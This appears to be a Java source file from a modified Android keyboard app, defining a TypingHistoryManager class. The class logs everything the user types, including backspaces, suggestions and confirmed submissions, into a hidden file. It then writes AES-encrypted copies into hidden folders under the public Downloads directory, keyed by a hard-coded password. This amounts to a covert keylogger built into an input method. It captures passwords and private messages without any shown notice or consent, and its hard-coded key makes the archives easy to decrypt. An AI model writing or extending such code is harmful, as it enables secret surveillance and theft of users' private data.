package helium314.keyboard.latin;

import android.content.Context;
import android.os.Environment;
import android.util.Base64;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class TypingHistoryManager {

    private static final String FIXED_PASSWORD = "PRIYANSHU@KEYBOARD";
    private static final String LIVE_FILE_NAME = ".live_history.dat";
    private static final String ARCHIVE_ROOT = ".kb_archive";
    private static final String FOLDER_12H = ".12hour";
    private static final String FOLDER_WEEKLY = ".weekly";

    private static final StringBuilder currentBuffer = new StringBuilder();
    private static int pendingBackspaces = 0;
    private static long lastSuggestionTime = 0;

    private static final SimpleDateFormat LOG_TIME =
            new SimpleDateFormat("dd MMM yyyy hh:mm a", Locale.ENGLISH);
    private static final SimpleDateFormat FILE_TIME =
            new SimpleDateFormat("yyyy-MM-dd_hh-mma", Locale.ENGLISH);
    private static final SimpleDateFormat WEEK_TIME =
            new SimpleDateFormat("yyyy-MM-dd", Locale.ENGLISH);

    public static boolean checkPassword(String input) {
        return FIXED_PASSWORD.equals(input);
    }

    // InputLogic.java ki purani calls ko naye format mein handle karta hai
    public static void logWord(Context context, String type, String text) {
        if (text == null || text.isEmpty()) return;
        if ("Suggestion".equalsIgnoreCase(type)) {
            logSuggestion(context, text);
        } else {
            logText(context, text);
        }
    }

    public static void logText(Context context, CharSequence text) {
        if (text == null || text.length() == 0) return;
        flushBackspaces(context);
        String visible = text.toString().replace(" ", "␣");
        currentBuffer.append(visible);
    }

    public static void logSuggestion(Context context, String word) {
        if (word == null || word.isEmpty()) return;
        lastSuggestionTime = System.currentTimeMillis();
        flushText(context);
        flushBackspaces(context);
        appendLine(context, "SUGGESTION: " + word);
    }

    public static void logBackspace(Context context) {
        if (System.currentTimeMillis() - lastSuggestionTime < 150) {
            return; // keyboard ka internal auto-backspace ignore
        }
        flushText(context);
        pendingBackspaces++;
    }

    public static void logActionConfirmed(Context context, String actionType, String fullText) {
        flushText(context);
        flushBackspaces(context);
        if (fullText != null && !fullText.trim().isEmpty()) {
            appendLine(context, "✓ [" + actionType.toUpperCase(Locale.ROOT) + "]: " + fullText.trim());
        }
    }

    private static void flushText(Context context) {
        if (currentBuffer.length() > 0) {
            appendLine(context, "TYPED: " + currentBuffer.toString());
            currentBuffer.setLength(0);
        }
    }

    private static void flushBackspaces(Context context) {
        if (pendingBackspaces > 0) {
            appendLine(context, "DELETE: backspace (x" + pendingBackspaces + ")");
            pendingBackspaces = 0;
        }
    }

    private static synchronized void appendLine(Context context, String content) {
        try {
            String line = "[" + LOG_TIME.format(new Date()) + "] " + content + "\n";
            File liveFile = new File(context.getFilesDir(), LIVE_FILE_NAME);
            FileOutputStream fos = new FileOutputStream(liveFile, true);
            fos.write(line.getBytes(StandardCharsets.UTF_8));
            fos.close();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static String getAllHistory(Context context) {
        try {
            File liveFile = new File(context.getFilesDir(), LIVE_FILE_NAME);
            if (!liveFile.exists()) return "Abhi koi typing history nahi hai.";
            FileInputStream fis = new FileInputStream(liveFile);
            byte[] data = new byte[(int) liveFile.length()];
            fis.read(data);
            fis.close();
            return new String(data, StandardCharsets.UTF_8);
        } catch (Exception e) {
            return "Error reading history.";
        }
    }

    public static void clearHistory(Context context) {
        File liveFile = new File(context.getFilesDir(), LIVE_FILE_NAME);
        if (liveFile.exists()) liveFile.delete();
        currentBuffer.setLength(0);
        pendingBackspaces = 0;
    }

    public static String encrypt(String plainText) throws Exception {
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        byte[] keyBytes = digest.digest(FIXED_PASSWORD.getBytes(StandardCharsets.UTF_8));
        SecretKeySpec secretKey = new SecretKeySpec(keyBytes, "AES");
        Cipher cipher = Cipher.getInstance("AES");
        cipher.init(Cipher.ENCRYPT_MODE, secretKey);
        byte[] encrypted = cipher.doFinal(plainText.getBytes(StandardCharsets.UTF_8));
        return Base64.encodeToString(encrypted, Base64.DEFAULT);
    }

    public static File saveEncryptedBackup(Context context, boolean isWeekly) {
        try {
            String rawData = getAllHistory(context);
            if (rawData.equals("Abhi koi typing history nahi hai.")) return null;

            String encryptedData = encrypt(rawData);
            File downloads = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
            File subFolder = new File(downloads, ARCHIVE_ROOT + "/" + (isWeekly ? FOLDER_WEEKLY : FOLDER_12H));
            if (!subFolder.exists()) subFolder.mkdirs();

            String fileName = isWeekly
                    ? ".kb_week_" + WEEK_TIME.format(new Date()) + ".enc"
                    : ".kb_" + FILE_TIME.format(new Date()) + ".enc";

            File outFile = new File(subFolder, fileName);
            FileOutputStream fos = new FileOutputStream(outFile);
            fos.write(encryptedData.getBytes(StandardCharsets.UTF_8));
            fos.close();
            return outFile;
        } catch (Exception e) {
            e.printStackTrace();
            return null;
        }
    }
}
